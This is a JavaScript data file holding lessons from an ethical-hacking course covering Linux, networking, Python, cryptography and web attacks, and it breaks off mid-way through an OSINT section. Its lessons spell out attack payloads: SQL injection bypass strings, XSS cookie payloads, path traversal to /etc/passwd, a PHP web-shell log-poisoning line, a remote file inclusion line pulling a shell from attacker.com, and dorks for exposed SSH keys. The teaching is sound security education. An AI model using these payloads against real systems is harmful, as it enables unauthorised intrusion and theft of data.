const curriculum = {
  meta: {
    name: "CyberForge",
    version: "1.0",
    tagline: "Your structured path from CS student to ethical hacker."
  },
  phases: [
    {
      id: "phase-1",
      title: "Foundations",
      subtitle: "Master the ground before you exploit it",
      icon: "⚡",
      difficulty: "beginner",
      color: "#00ff88",
      available: true,
      topics: [
        {
          id: "linux-basics",
          title: "Linux CLI Basics",
          duration: "3 hrs",
          summary: "All hacking happens in the terminal. Learn to navigate, control files, manage processes, and pipe commands like a pro.",
          content: `
            <h2>Introduction to the Linux Command Line</h2>
            <p>Welcome to the foundational skill of cybersecurity: The Linux Terminal. When you compromise a target system, you almost never get a graphical user interface (GUI). You get a reverse shell. If you don't know how to navigate via command line, you will be completely stuck.</p>
            
            <h3>1. The Navigation Basics</h3>
            <p>Every journey starts with moving around. In Linux, everything is a file, and everything is organized in a hierarchical directory structure starting from the root (<code>/</code>).</p>
            <ul>
                <li><code>pwd</code>: Print Working Directory. Tells you exactly where you are.</li>
                <li><code>ls -la</code>: List all files, including hidden ones (starting with a dot), in long format (showing permissions and ownership).</li>
                <li><code>cd /var/www/html</code>: Change Directory. Moves you to the specified path.</li>
            </ul>

            <h3>2. File Management & Permissions</h3>
            <p>Understanding permissions is critical. Many privilege escalation attacks rely on finding files with weak permissions.</p>
            <pre><code>$ ls -la /etc/shadow
-rw-r----- 1 root shadow 1.2K Oct 10 09:34 /etc/shadow</code></pre>
            <p>The <code>-rw-r-----</code> means the owner (root) can read/write, the group (shadow) can read, and others have no access. To modify permissions, we use <code>chmod</code>. To modify ownership, we use <code>chown</code>.</p>
            
            <h3>3. Pipelining & Power Tools</h3>
            <p>The true power of Linux comes from chaining small tools together using the pipe <code>|</code> operator. The output of the left command becomes the input of the right command.</p>
            <ul>
                <li><code>cat access.log | grep "GET /admin"</code> - Searches for admin access attempts.</li>
                <li><code>grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c</code> - Extracts, counts, and sorts all IP addresses that failed to login via SSH.</li>
            </ul>

            <h3>Lab Exercise</h3>
            <p>Practice these commands in the terminal lab environment provided below. Try navigating the filesystem and using <code>ls</code> to explore the directory structure.</p>
          `,
          keyPoints: [
            "Navigation: cd, ls, pwd, find, locate",
            "File permissions: chmod, chown, rwx model",
            "Process management: ps, top, kill, jobs",
            "Power tools: grep, awk, sed, cut, sort",
            "SSH: remote access and key-based auth"
          ],
          resources: [
            { name: "OverTheWire: Bandit", url: "https://overthewire.org/wargames/bandit/", type: "lab", label: "Wargame" },
            { name: "linuxcommand.org", url: "https://linuxcommand.org/lc3_learning_the_shell.php", type: "reading", label: "Reading" }
          ],
          labId: "linux-terminal"
        },
        {
          id: "networking",
          title: "Networking Fundamentals",
          duration: "3 hrs",
          summary: "You can't hack what you don't understand. Learn how data moves across networks — from your laptop to a server and back.",
          content: `
            <h2>Networking for Hackers</h2>
            <p>Networks are the roads and highways of the internet. If you don't know the rules of the road, you can't bypass the toll booths or hijack the cargo.</p>
            
            <h3>1. The OSI Model</h3>
            <p>The Open Systems Interconnection (OSI) model is a conceptual framework describing network communication across 7 layers. Hackers target specific layers depending on the attack:</p>
            <ul>
                <li><strong>Layer 2 (Data Link):</strong> ARP Spoofing, MAC Flooding</li>
                <li><strong>Layer 3 (Network):</strong> IP Spoofing, Ping of Death, Route manipulation</li>
                <li><strong>Layer 4 (Transport):</strong> SYN Floods, Port Scanning</li>
                <li><strong>Layer 7 (Application):</strong> SQLi, XSS, HTTP attacks</li>
            </ul>

            <h3>2. TCP vs UDP</h3>
            <p>Transmission Control Protocol (TCP) is a <strong>connection-oriented</strong> protocol. It guarantees delivery through a "Three-Way Handshake" (SYN -> SYN-ACK -> ACK). Most port scanners (like Nmap) analyze this handshake to determine if a port is open.</p>
            <p>User Datagram Protocol (UDP) is <strong>connectionless</strong>. It "fires and forgets", making it faster but unreliable. DNS (Port 53) uses UDP.</p>

            <h3>3. IP Addressing and Ports</h3>
            <p>An IP address identifies a device on a network (like a street address). A Port identifies the specific service running on that device (like an apartment number).</p>
            <pre><code>Crucial Ports to Memorize:
21: FTP (File Transfer)
22: SSH (Secure Shell)
80: HTTP (Web Traffic - unencrypted)
443: HTTPS (Web Traffic - encrypted)
3306: MySQL (Database)
3389: RDP (Remote Desktop)</code></pre>
            
            <h3>4. Subnetting & CIDR</h3>
            <p>CIDR notation (e.g., <code>192.168.1.0/24</code>) defines the size of a network. A <code>/24</code> network has 256 IP addresses (254 usable). During reconnaissance, understanding the target's subnet ensures you map the entire attack surface.</p>
          `,
          keyPoints: [
            "OSI model — which layer does what",
            "TCP/IP, UDP — how packets travel",
            "IP addressing and subnetting (CIDR)",
            "DNS — from domain to IP",
            "HTTP/HTTPS — request/response cycle",
            "Common ports: 22, 80, 443, 3306, 3389"
          ],
          resources: [
            { name: "TryHackMe: Pre-Security", url: "https://tryhackme.com/path/outline/presecurity", type: "course", label: "Free" },
            { name: "Professor Messer Networking", url: "https://www.professormesser.com/network-plus/n10-008/n10-008-training-course/", type: "video", label: "Video" },
            { name: "Subnet Calculator", url: "https://www.subnet-calculator.com/", type: "tool", label: "Tool" }
          ],
          labId: null
        },
        {
          id: "python-hacking",
          title: "Python for Hackers",
          duration: "4 hrs",
          summary: "You already know Python. Now use it offensively. Automate recon, write scanners, build exploits, parse data — Python is the hacker's Swiss Army knife.",
          summary: "Learn to build your own tools. Python is the lingua franca of security. We will write scripts to automate our attacks.",
          content: `
            <h2>Python for Hackers</h2>
            <p>While tools like Nmap and Metasploit are powerful, relying solely on them makes you a "Script Kiddie". To be an elite hacker, you must be able to write your own exploits, modify existing ones, and automate your workflows. Python is the language of choice for this.</p>
            
            <h3>1. Sockets & Network Connections</h3>
            <p>At the core of all network tools is the Socket. In Python, the <code>socket</code> library allows us to build custom TCP/UDP connections.</p>
            <pre><code>import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("192.168.1.10", 80))
s.send(b"GET / HTTP/1.1\\r\\nHost: 192.168.1.10\\r\\n\\r\\n")
print(s.recv(1024).decode())
s.close()</code></pre>
            <p>This tiny script is the foundation of port scanners, banner grabbers, and custom HTTP clients.</p>

            <h3>2. The Requests Library</h3>
            <p>For web hacking, raw sockets are too low-level. The <code>requests</code> library is the standard for interacting with HTTP endpoints, testing APIs, and brute-forcing login portals.</p>
            <pre><code>import requests

target = "http://target.com/login"
data = {"username": "admin", "password": "password123"}
res = requests.post(target, data=data)

if "Welcome" in res.text:
    print("Login successful!")</code></pre>

            <h3>3. Packet Manipulation with Scapy</h3>
            <p>When you need to go lower than TCP (e.g., crafting raw ICMP packets, ARP spoofing, or custom SYN floods), Scapy is the ultimate tool. It allows you to forge packets layer by layer.</p>
            <pre><code>from scapy.all import *

# Craft an ICMP ping packet
packet = IP(dst="8.8.8.8")/ICMP()
reply = sr1(packet, timeout=2)
if reply:
    print("Host is up!")</code></pre>
          `,
          keyPoints: [
            "Basic syntax, data structures, and OOP",
            "File handling and parsing logs",
            "Sockets for raw TCP/UDP connections",
            "HTTP requests for web scraping/brute forcing",
            "Scapy for custom packet generation"
          ],
          resources: [
            { name: "Black Hat Python (Book)", url: "https://nostarch.com/black-hat-python-2nd-edition", type: "reading", label: "Book" },
            { name: "TryHackMe: Python Basics", url: "https://tryhackme.com/module/python-for-cyber-security", type: "course", label: "Free" }
          ],
          labId: null
        },
        {
          id: "cryptography",
          title: "Cryptography Basics",
          duration: "2 hrs",
          summary: "Understand what you're breaking. Hashing, symmetric/asymmetric encryption, PKI — without this, you won't understand 80% of modern attacks.",
          content: `
            <h2>Cryptography Basics</h2>
            <p>Cryptography is the foundation of digital security. You cannot bypass encryption or steal credentials if you don't understand how they are protected. Hackers don't usually "break" encryption algorithms; they attack the implementation, key management, or steal the keys directly.</p>
            
            <h3>1. Hashing vs. Encryption</h3>
            <p>This is the most common beginner mistake. <strong>Encryption is a two-way function</strong> (data can be encrypted and decrypted). <strong>Hashing is a one-way function</strong> (data goes in, a fixed-length string comes out, but it cannot be reversed).</p>
            <ul>
                <li><strong>Hashes:</strong> MD5, SHA-1, SHA-256. Used for password storage and verifying file integrity. If two different files produce the same hash, it's called a <em>collision</em>.</li>
                <li><strong>Symmetric Encryption:</strong> AES, DES. Uses the <em>same key</em> to encrypt and decrypt. Fast, but sharing the key securely is difficult.</li>
                <li><strong>Asymmetric Encryption:</strong> RSA, ECC. Uses a <em>Public Key</em> to encrypt and a <em>Private Key</em> to decrypt. Slower, but solves the key distribution problem.</li>
            </ul>

            <h3>2. Public Key Infrastructure (PKI) & TLS</h3>
            <p>PKI is how the internet establishes trust. When you visit an HTTPS website, your browser uses asymmetric encryption to securely exchange a symmetric session key, which is then used for fast, secure communication. Attackers target this process via SSL Stripping or Man-in-the-Middle attacks.</p>

            <h3>3. Common Cryptographic Attacks</h3>
            <p>As a hacker, you look for bad implementations:</p>
            <ul>
                <li><strong>Length Extension Attacks:</strong> Exploiting poorly implemented MACs (Message Authentication Codes).</li>
                <li><strong>Padding Oracles:</strong> Exploiting error messages in block ciphers to decrypt data without the key.</li>
                <li><strong>Weak Keys:</strong> Cracking poorly generated RSA keys (e.g., Debian's random number generator bug in 2008).</li>
            </ul>
          `,
          keyPoints: [
            "Hashing: MD5, SHA-1, SHA-256 — one-way, not encryption",
            "Symmetric encryption: AES — same key for encrypt/decrypt",
            "Asymmetric: RSA — public key encrypts, private decrypts",
            "PKI and SSL/TLS — how HTTPS works",
            "Common attacks: hash collision, padding oracle, weak keys",
            "CryptoHack challenges"
          ],
          resources: [
            { name: "CryptoHack Platform", url: "https://cryptohack.org/", type: "lab", label: "Free" },
            { name: "Computerphile: Encryption", url: "https://www.youtube.com/user/Computerphile", type: "video", label: "YouTube" },
            { name: "Khan Academy: Cryptography", url: "https://www.khanacademy.org/computing/computer-science/cryptography", type: "course", label: "Free" }
          ],
          labId: null
        },
        {
          id: "lab-setup",
          title: "Lab Environment Setup",
          duration: "1 hr",
          summary: "Never hack from your main machine. Set up an isolated lab with Kali Linux. This is your legal, safe sandbox for everything that follows.",
          content: `
            <h2>Lab Environment Setup</h2>
            <p>Professional hackers never launch attacks from their personal host operating system. It leaves artifacts, opens you up to counter-attacks, and is generally bad OPSEC (Operational Security). You need an isolated laboratory.</p>
            
            <h3>1. The Hypervisor</h3>
            <p>A hypervisor allows you to run virtual machines (VMs) inside your main operating system. The most common free tools are <strong>VirtualBox</strong> and <strong>VMware Workstation Player</strong>. When setting up VMs, always use <em>Snapshots</em> before doing anything dangerous, so you can revert instantly if you break the system.</p>

            <h3>2. Kali Linux & ParrotOS</h3>
            <p>While you can hack from Windows, Linux is built for it. <strong>Kali Linux</strong> (by Offensive Security) is the industry standard. It comes pre-installed with over 600 security tools. <strong>ParrotOS</strong> is a popular, lightweight alternative. Both are Debian-based.</p>

            <h3>3. VM Networking: The Danger Zone</h3>
            <p>Understanding how your VM connects to the host is critical to prevent accidental exposure:</p>
            <ul>
                <li><strong>NAT (Network Address Translation):</strong> The VM shares the host's IP for outbound traffic. Safe for general browsing and TryHackMe VPNs.</li>
                <li><strong>Bridged Adapter:</strong> The VM gets its own IP on your physical local network. Use with extreme caution.</li>
                <li><strong>Host-Only Adapter:</strong> Creates an isolated network between the host and VMs. Perfect for practicing malware analysis or attacking local vulnerable VMs like Metasploitable.</li>
            </ul>

            <h3>4. Cloud Labs vs. Local Labs</h3>
            <p>If your machine doesn't have the RAM to run VMs (minimum 8GB recommended), platforms like TryHackMe and HackTheBox offer in-browser, cloud-based AttackBoxes. These require zero setup and are perfect for beginners.</p>
          `,
          keyPoints: [
            "VirtualBox or VMware — hypervisor setup",
            "Kali Linux — the hacker OS: install + configure",
            "Snapshot workflow — always snapshot before attacking",
            "Network modes: NAT vs Host-Only vs Bridged",
            "Alternative: TryHackMe AttackBox (no install needed)",
            "Essential tools pre-installed in Kali"
          ],
          resources: [
            { name: "Kali Linux Official Docs", url: "https://www.kali.org/docs/", type: "reading", label: "Official" },
            { name: "TryHackMe AttackBox", url: "https://tryhackme.com/", type: "tool", label: "No Install" },
            { name: "VirtualBox Download", url: "https://www.virtualbox.org/", type: "tool", label: "Free" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-2",
      title: "Web Hacking",
      subtitle: "Break the web before you build it",
      icon: "🕸",
      difficulty: "intermediate",
      color: "#ffd32a",
      available: true,
      topics: [
        {
          id: "how-web-works",
          title: "How Web Apps Work",
          duration: "2 hrs",
          summary: "Before breaking a web app, understand how it breathes. HTTP, cookies, sessions, CORS — you need to see the invisible scaffolding of every website.",
          content: `
            <h2>How Web Apps Work</h2>
            <p>You cannot hack what you don't understand. A web application is essentially a conversation between a Client (your browser) and a Server (the backend). This conversation happens over HTTP.</p>
            
            <h3>1. The HTTP Protocol</h3>
            <p>HTTP is a stateless, text-based protocol. Every time you click a link, your browser sends a <strong>Request</strong>, and the server replies with a <strong>Response</strong>.</p>
            <pre><code>GET /profile HTTP/1.1
Host: www.target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Cookie: session_id=abc123xyz</code></pre>
            <p>The Server responds:</p>
            <pre><code>HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: tracking_id=98765

&lt;html&gt;Welcome back!&lt;/html&gt;</code></pre>

            <h3>2. State & Sessions</h3>
            <p>Because HTTP is "stateless", it forgets who you are after every request. To stay logged in, servers give your browser a token (usually a Cookie or JWT) upon login. Your browser automatically attaches this Cookie to every subsequent request.</p>
            <p><strong>Hacker Concept:</strong> If you steal someone's Cookie (via XSS) or guess their JWT, you <em>become</em> them. No password required.</p>

            <h3>3. Same-Origin Policy (SOP) & CORS</h3>
            <p>SOP is the bedrock of browser security. It prevents JavaScript running on <code>evil.com</code> from reading data from <code>bank.com</code>. CORS (Cross-Origin Resource Sharing) is a mechanism that allows servers to relax the SOP. Misconfigured CORS policies (e.g., <code>Access-Control-Allow-Origin: *</code>) are a major vulnerability.</p>

            <h3>4. Interception Proxies</h3>
            <p>As a hacker, you don't use a normal browser. You use an interception proxy like <strong>Burp Suite</strong>. It sits between your browser and the server, allowing you to pause, inspect, modify, and drop HTTP requests before they leave your computer.</p>
          `,
          keyPoints: [
            "HTTP methods: GET, POST, PUT, DELETE, OPTIONS",
            "Request/response anatomy — headers, body, status codes",
            "Cookies vs localStorage vs sessionStorage",
            "Sessions and JWTs — how auth state is maintained",
            "Same-Origin Policy and CORS",
            "Browser DevTools — your first hacking tool"
          ],
          resources: [
            { name: "MDN: HTTP Overview", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Overview", type: "reading", label: "Free" },
            { name: "TryHackMe: How the Web Works", url: "https://tryhackme.com/module/how-the-web-works", type: "course", label: "Free" },
            { name: "Burp Suite Community", url: "https://portswigger.net/burp/communitydownload", type: "tool", label: "Free Tool" }
          ],
          labId: null
        },
        {
          id: "owasp-top10",
          title: "OWASP Top 10",
          duration: "2 hrs",
          summary: "The bible of web vulnerabilities. Every penetration tester and every developer needs to know this list. Learn what each vulnerability means and why it exists.",
          content: `
            <h2>The OWASP Top 10</h2>
            <p>The Open Worldwide Application Security Project (OWASP) Top 10 is the universally recognized awareness document that represents a broad consensus about the most critical security risks to web applications.</p>
            
            <h3>1. A01: Broken Access Control</h3>
            <p>Currently the #1 risk. Occurs when a user can access data or perform actions outside their intended permissions. Examples include <strong>IDOR (Insecure Direct Object Reference)</strong> where changing an ID in a URL (e.g., <code>user_id=123</code> to <code>124</code>) grants access to another user's account.</p>

            <h3>2. A02: Cryptographic Failures</h3>
            <p>Previously known as Sensitive Data Exposure. This covers storing passwords in plain text, using deprecated hash functions (MD5), or transmitting credit card numbers over unencrypted HTTP connections.</p>

            <h3>3. A03: Injection</h3>
            <p>Injection flaws, such as SQL Injection (SQLi), NoSQL Injection, OS Command Injection, and LDAP Injection, occur when untrusted user data is sent to an interpreter as part of a command or query. The attacker's hostile data tricks the interpreter into executing unintended commands.</p>

            <h3>4. Modern Shifts</h3>
            <p>The list evolves. Modern additions include <strong>A10: Server-Side Request Forgery (SSRF)</strong>, which occurs when a web application fetches a remote resource without validating the user-supplied URL. Attackers use SSRF to make the server attack its own internal network (e.g., pulling AWS metadata from <code>169.254.169.254</code>).</p>
          `,
          keyPoints: [
            "A01: Broken Access Control",
            "A02: Cryptographic Failures",
            "A03: Injection (SQLi, XSS, etc.)",
            "A04: Insecure Design",
            "A05: Security Misconfiguration",
            "A06–A10: Vulnerable Components, Auth Failures, Integrity Failures, Logging Failures, SSRF"
          ],
          resources: [
            { name: "OWASP Official Top 10", url: "https://owasp.org/Top10/", type: "reading", label: "Official" },
            { name: "TryHackMe: OWASP Top 10", url: "https://tryhackme.com/room/owasptop10", type: "lab", label: "Free" },
            { name: "PortSwigger: Web Security Overview", url: "https://portswigger.net/web-security", type: "course", label: "Free" }
          ],
          labId: null
        },
        {
          id: "sql-injection",
          title: "SQL Injection",
          duration: "3 hrs",
          summary: "The most famous web vulnerability. Still found in real apps. As a CS student who knows SQL, you already have 80% of the knowledge — now weaponize it.",
          content: `
            <h2>SQL Injection (SQLi)</h2>
            <p>SQL Injection is an attack where malicious SQL statements are inserted into entry fields for execution. It allows an attacker to view data they normally couldn't, modify data, bypass authentication, or even achieve full remote code execution on the database server.</p>
            
            <h3>1. The Logic of SQLi</h3>
            <p>Consider a vulnerable login query:</p>
            <pre><code>SELECT * FROM users WHERE username = '$_POST["user"]' AND password = '$_POST["pass"]'</code></pre>
            <p>If an attacker enters <code>admin' OR 1=1 -- </code> as the username, the query becomes:</p>
            <pre><code>SELECT * FROM users WHERE username = 'admin' OR 1=1 -- AND password = '...'</code></pre>
            <p>Because <code>1=1</code> is always true, and the rest is commented out by <code>--</code>, the database returns the admin user record. Authentication bypassed.</p>

            <h3>2. Types of SQL Injection</h3>
            <ul>
                <li><strong>In-Band (Classic):</strong> The attacker uses the same channel (the web page) to extract data. Example: <code>UNION SELECT username, password FROM users--</code></li>
                <li><strong>Error-Based:</strong> Forcing the database to generate an error containing the requested data. Example: <code>extractvalue(1, concat(0x7e, version()))</code></li>
                <li><strong>Blind (Inferential):</strong> The application doesn't return data or errors. The attacker asks the database True/False questions. E.g., <code>AND substring(version(),1,1)='5'</code>. If the page loads normally, the first character is 5.</li>
                <li><strong>Time-Based Blind:</strong> Asking the database to sleep if a condition is true. <code>IF(substring(version(),1,1)='5', SLEEP(5), 0)</code></li>
            </ul>

            <h3>3. Automating with SQLMap</h3>
            <p><code>sqlmap</code> is a powerful open-source penetration testing tool that automates the process of detecting and exploiting SQL injection flaws. Once an injection point is found, running <code>sqlmap -u "http://target.com/?id=1" --dbs</code> will dump the databases.</p>
          `,
          keyPoints: [
            "Classic SQLi: breaking out of string context with ' OR 1=1 --",
            "Union-based: extract data from other tables",
            "Error-based: get info from database error messages",
            "Blind SQLi: boolean and time-based when no output shown",
            "SQLMap — automate detection and exploitation",
            "Prevention: prepared statements, parameterized queries"
          ],
          resources: [
            { name: "PortSwigger: SQL Injection Labs", url: "https://portswigger.net/web-security/sql-injection", type: "lab", label: "Free" },
            { name: "TryHackMe: SQL Injection", url: "https://tryhackme.com/room/sqlinjectionlm", type: "lab", label: "Free" },
            { name: "HackTheBox: SQL Injection Fundamentals", url: "https://academy.hackthebox.com/module/details/33", type: "course", label: "Paid" }
          ],
          labId: "sqli-simulation"
        },
        {
          id: "xss",
          title: "Cross-Site Scripting (XSS)",
          duration: "3 hrs",
          summary: "Inject JavaScript into a victim's browser. Steal sessions, redirect users, log keystrokes. XSS is everywhere and still #3 on OWASP.",
          content: `
            <h2>Cross-Site Scripting (XSS)</h2>
            <p>While SQL Injection attacks the <em>server's database</em>, XSS attacks the <em>victim's browser</em>. It occurs when an application includes untrusted data in a web page without proper validation or escaping.</p>
            
            <h3>1. The Impact of XSS</h3>
            <p>If an attacker can execute JavaScript in your browser, they can do anything you can do on that website. They can read your <code>document.cookie</code> and steal your session. They can log your keystrokes using a custom keylogger script. They can force you to make state-changing requests (like changing your password) without your consent.</p>

            <h3>2. The Three Types of XSS</h3>
            <ul>
                <li><strong>Reflected XSS:</strong> The malicious script comes from the current HTTP request. Example: A search page URL <code>?q=&lt;script&gt;alert(1)&lt;/script&gt;</code> that prints the query directly to the page. The attacker must trick the victim into clicking the link.</li>
                <li><strong>Stored XSS:</strong> The malicious script is permanently stored on the target servers (e.g., in a forum post or comment section). Any user who views the page is automatically attacked. This is highly dangerous.</li>
                <li><strong>DOM-Based XSS:</strong> The vulnerability exists entirely in the client-side code. The server never sees the payload. It happens when JS reads data from an unsafe source (like <code>window.location.hash</code>) and passes it to an unsafe sink (like <code>innerHTML</code>).</li>
            </ul>

            <h3>3. Payloads & Bypasses</h3>
            <p>Modern applications try to filter <code>&lt;script&gt;</code> tags. Hackers bypass this using HTML event handlers or other tags.</p>
            <pre><code>&lt;img src="x" onerror="alert(document.cookie)"&gt;
&lt;svg/onload=alert(1)&gt;
&lt;a href="javascript:alert(1)"&gt;Click Me&lt;/a&gt;</code></pre>
          `,
          keyPoints: [
            "Reflected XSS: payload in URL, executed immediately",
            "Stored XSS: payload saved in DB, hits every visitor",
            "DOM-based XSS: client-side JavaScript processes attacker input",
            "Payloads: <script>alert(1)</script>, event handlers, SVG",
            "Real impact: session hijacking via document.cookie",
            "Prevention: output encoding, CSP headers, DOMPurify"
          ],
          resources: [
            { name: "PortSwigger: XSS Labs", url: "https://portswigger.net/web-security/cross-site-scripting", type: "lab", label: "Free" },
            { name: "TryHackMe: XSS", url: "https://tryhackme.com/room/xssgi", type: "lab", label: "Free" },
            { name: "XSS Game by Google", url: "https://xss-game.appspot.com/", type: "lab", label: "Free" }
          ],
          labId: null
        },
        {
          id: "broken-auth",
          title: "Broken Authentication",
          duration: "2 hrs",
          summary: "When login systems fail. Brute force, credential stuffing, weak tokens — authentication is the front door and it's often unlocked.",
          content: `
            <h2>Broken Authentication</h2>
            <p>Authentication mechanisms are often the only barrier between an attacker and a full system compromise. Broken authentication occurs when an application incorrectly implements session management or credential verification.</p>
            
            <h3>1. Brute Force & Credential Stuffing</h3>
            <p><strong>Brute Force:</strong> Systematically guessing passwords (e.g., trying every word in the dictionary). Tools like <em>Hydra</em> or <em>Burp Suite Intruder</em> automate this.</p>
            <p><strong>Credential Stuffing:</strong> Attackers use lists of leaked usernames and passwords from previous breaches (like the RockYou dataset) and test them against your site. Because humans reuse passwords, this is highly effective.</p>

            <h3>2. Weak Session Management</h3>
            <p>If a session ID is predictable (e.g., <code>SessionID=123</code>, then the next user gets <code>124</code>), an attacker can hijack active sessions. Session IDs must be long, cryptographically random strings.</p>

            <h3>3. JWT Vulnerabilities</h3>
            <p>JSON Web Tokens (JWTs) are popular for modern APIs. They consist of a Header, Payload, and Signature. Common attacks include:</p>
            <ul>
                <li><strong>None Algorithm:</strong> Changing the algorithm header to "None" to bypass signature verification entirely.</li>
                <li><strong>Secret Brute Forcing:</strong> If the HMAC secret is weak (e.g., "secret123"), attackers can crack it offline using Hashcat and sign their own admin tokens.</li>
            </ul>
          `,
          keyPoints: [
            "Brute force attacks — Hydra, Burp Intruder",
            "Credential stuffing — reusing leaked passwords",
            "Default credentials — admin/admin still works in 2025",
            "Weak session tokens — predictable or short JWTs",
            "Password reset flaws — guessable tokens",
            "MFA bypass techniques"
          ],
          resources: [
            { name: "PortSwigger: Authentication Labs", url: "https://portswigger.net/web-security/authentication", type: "lab", label: "Free" },
            { name: "TryHackMe: Authentication Bypass", url: "https://tryhackme.com/room/authenticationbypass", type: "lab", label: "Free" }
          ],
          labId: null
        },
        {
          id: "idor",
          title: "IDOR & Broken Access Control",
          duration: "2 hrs",
          summary: "Access data you shouldn't. Change /user/1234 to /user/1235 — that's IDOR. The most common API vulnerability and stupidly easy to find.",
          content: `
            <h2>Insecure Direct Object Reference (IDOR)</h2>
            <p>IDOR is a subcategory of Broken Access Control. It occurs when an application exposes a reference to an internal implementation object (like a database key or a file) without properly verifying that the user is authorized to access it.</p>
            
            <h3>1. The Classic Example</h3>
            <p>Imagine you log in to your bank and click "View Receipt". The URL looks like this:</p>
            <pre><code>https://bank.com/receipt?id=8001</code></pre>
            <p>What happens if you change <code>8001</code> to <code>8002</code>? If the application fetches the receipt for transaction 8002 without checking if <em>your</em> session actually owns it, you've just found an IDOR vulnerability.</p>

            <h3>2. Horizontal vs. Vertical IDOR</h3>
            <ul>
                <li><strong>Horizontal:</strong> Accessing data of another user with the <em>same privilege level</em> (e.g., User A viewing User B's profile).</li>
                <li><strong>Vertical:</strong> Accessing functions or data reserved for a <em>higher privilege level</em> (e.g., User A accessing <code>/admin/delete_user?id=5</code>).</li>
            </ul>

            <h3>3. Finding IDORs in Modern Apps</h3>
            <p>Modern applications rarely use simple integers in URLs anymore. However, IDORs often hide in REST APIs, GraphQL queries, or JSON payloads during POST/PUT requests. Tools like Burp Suite's <em>Autorize</em> extension help automate the discovery of these flaws by replaying your high-privilege requests with low-privilege cookies.</p>
          `,
          keyPoints: [
            "Insecure Direct Object References — changing IDs in URLs",
            "Horizontal privilege escalation — accessing other users' data",
            "Vertical privilege escalation — accessing admin functions",
            "API fuzzing — cycling through IDs programmatically",
            "Mass assignment — sending extra fields in JSON",
            "Prevention: server-side authorization on every request"
          ],
          resources: [
            { name: "PortSwigger: Access Control Labs", url: "https://portswigger.net/web-security/access-control", type: "lab", label: "Free" },
            { name: "TryHackMe: IDOR", url: "https://tryhackme.com/room/idor", type: "lab", label: "Free" }
          ],
          labId: null
        },
        {
          id: "file-inclusion",
          title: "File Inclusion & Path Traversal",
          duration: "2 hrs",
          summary: "Read files on the server you're not supposed to. From config files to /etc/passwd to full RCE — LFI is underrated and powerful.",
          content: `
            <h2>File Inclusion & Path Traversal</h2>
            <p>Web applications often include or read local files dynamically based on user input. If this input isn't sanitized, attackers can manipulate it to read sensitive files on the server, or even execute code.</p>
            
            <h3>1. Directory Traversal</h3>
            <p>Also known as "dot-dot-slash" (<code>../</code>) attacks. If an application loads an image via <code>?file=logo.png</code>, an attacker can try:</p>
            <pre><code>?file=../../../../../etc/passwd</code></pre>
            <p>If successful, this will navigate up the directory tree to the root and read the Linux password file.</p>

            <h3>2. Local File Inclusion (LFI)</h3>
            <p>LFI is worse than Traversal. Instead of just <em>reading</em> the file, the server <em>executes</em> it. For example, in PHP, using <code>include($_GET['page'])</code> is highly dangerous.</p>
            <p><strong>LFI to RCE (Remote Code Execution):</strong> Attackers can escalate LFI into full RCE by poisoning log files. If you can inject PHP code into the Apache access log (e.g., by setting your User-Agent to <code>&lt;?php system($_GET['cmd']); ?&gt;</code>), you can then use LFI to include the log file, causing the server to execute your injected code.</p>

            <h3>3. Remote File Inclusion (RFI)</h3>
            <p>If the server is misconfigured (e.g., <code>allow_url_include=On</code> in PHP), an attacker can pass a remote URL instead of a local file path:</p>
            <pre><code>?page=http://attacker.com/evil_shell.txt</code></pre>
            <p>The server downloads and executes the attacker's shell immediately.</p>
          `,
          keyPoints: [
            "Path traversal: ../../etc/passwd in file parameters",
            "LFI: Local File Inclusion — include server-side files",
            "LFI to RCE: via log poisoning, PHP wrappers",
            "RFI: Remote File Inclusion — include attacker-hosted files",
            "Null byte bypass: filename.php%00.jpg",
            "Prevention: whitelist allowed files, never trust user path input"
          ],
          resources: [
            { name: "PortSwigger: File Path Traversal", url: "https://portswigger.net/web-security/file-path-traversal", type: "lab", label: "Free" },
            { name: "TryHackMe: File Inclusion", url: "https://tryhackme.com/room/fileinc", type: "lab", label: "Free" }
          ],
          labId: null
        }
      ]
    },
    {
      id: "phase-3",
      title: "Network Attacks",
      subtitle: "Own the network, own the machine",
      icon: "📡",
      difficulty: "intermediate",
      color: "#ff9f43",
      available: true,
      topics: [
        {
          id: "osint",
          title: "Recon & OSINT",
          duration: "3 hrs",
          summary: "Open Source Intelligence. Learn to gather publicly available data to map your target's digital footprint before touching their servers.",
          content: `
            <h2>Open Source Intelligence (OSINT)</h2>
            <p>Reconnaissance is 80% of a successful engagement. Before sending a single packet to the target server, you can gather an immense amount of intelligence from public sources without alerting the target's defenses.</p>
            
            <h3>1. Search Engine Dorking</h3>
            <p>Search engines index everything, including things they shouldn't. "Google Dorking" involves using advanced operators to uncover hidden files, vulnerable servers, and exposed credentials.</p>
            <ul>
                <li><code>site:target.com filetype:pdf</code> - Finds all PDFs on the target domain (great for metadata extraction).</li>
                <li><code>intitle:"index of" "id_rsa"</code> - Finds exposed SSH private keys.</li>
                <li><code>inurl:admin.php</code> - Locates potential administrative panels.</li>
            </ul>

            <h3>2. DNS Intelligence</h3>
            <p>A company's DNS records reveal their infrastructure, email providers, and subdomains. Finding forgotten subdomains (e.g., <code>dev.target.com</code>, <code>staging-old.target.com</code>) is a goldmine for attackers, as these often run outdated software.</p>
            <p>Tools used: <code>nslookup</code>, <code>dig</code>, <code>dnsrecon</code>, <code>sublist3r</code>, <code>Amass</code>.</p>

            <h3>3. Shodan: The Hacker's Search Engine</h3>
            <p>While Google indexes websites, <a href="https://shodan.io" target="_blank" style="color: var(--accent-color);">Shodan</a> indexes IoT devices, servers, and open ports. You can search for specific software versions, industrial control systems, or even open webcams.</p>
            <pre><code># Shodan search examples
port:3389 has_screenshot:true
apache 2.2.8
org:"Target Corporation"</code></pre>

            <h3>4. People and Organization Intel</h3>
            <p>Attackers build profiles on employees for spear-phishing campaigns. LinkedIn reveals organizational structures and tech stacks (e.g., an engineer complaining about managing legacy IIS servers). Tools like <code>theHarvester</code> can scrape emails automatically.</p>
          `,
          keyPoints: [
            "Passive vs Active Recon",
            "Google Dorks for finding sensitive files",
            "DNS Enumeration (subdomains, MX records)",
            "Shodan for finding exposed infrastructure",
            "Social Media mapping for phishing"
          ],
          resources: [
            { name: "OSINT Framework", url: "https://osintframework.com/", type: "tool", label: "Tool" },
